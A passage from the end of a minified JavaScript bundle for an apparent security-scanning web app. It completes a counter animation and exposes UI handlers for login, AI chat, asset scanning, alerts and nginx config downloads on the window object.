I=Math.min((w-y)/h,1),C=1-Math.pow(1-I,3),P=Math.floor(m+(v-m)*C);p.textContent=P+b,I<1&&requestAnimationFrame(x)}requestAnimationFrame(x)})}document.querySelector(".counter[data-count]")&&setTimeout(g,300),window.navigateTo=bi,window.toggleAIChat=wd,window.sendAIMessage=Ur,window.askAIQuick=zd,window.analyzeFixer=Td,window.loadSampleConfig=Cd,window.clearFixer=Id,window.doLogin=Bn,window.doRegister=Xt,window.doLogout=Nr,window.refreshAuthChallenge=ud,window.copyApiToken=fd,window.doResetPassword=gd,window.toggleAuthForm=jr,window.showProfileTab=Pd,window.markAllAlertsRead=ya,window.toggleSetting=Hd,window.saveNotificationSettings=ka,window.toggleApiKeyVisibility=$d,window.saveAIConfig=jd,window.clearAIConfig=Nd,window.loadCreditsUsage=Gi,window.updateUserCredits=je,window.scanAsset=Sl,window.extractError=Dt,window.friendlyError=on,window.showToast=z,window.isLoggedIn=le,window.toggleAISetting=Dd,window.editAsset=kl,window.deleteAsset=_l,window.createMonitor=bd,window.aiSend=$r,window.aiAsk=Dr,window.createTeam=xl,window.showEvolutionDetail=md,window.markAlertRead=ba,window.loadEvolution=an;try{Hl()}catch(c){console.warn("initBillingPage error:",c)}document.body.addEventListener("click",function(c){c.target.closest('[data-action="add-asset"]')&&(c.preventDefault(),wl())})});typeof window<"u"&&(window.downloadNginxConf=Od,window.downloadRepairReport=Md);typeof window<"u"&&(window.copyText=Rd,window.submitFindingFeedback=vd);
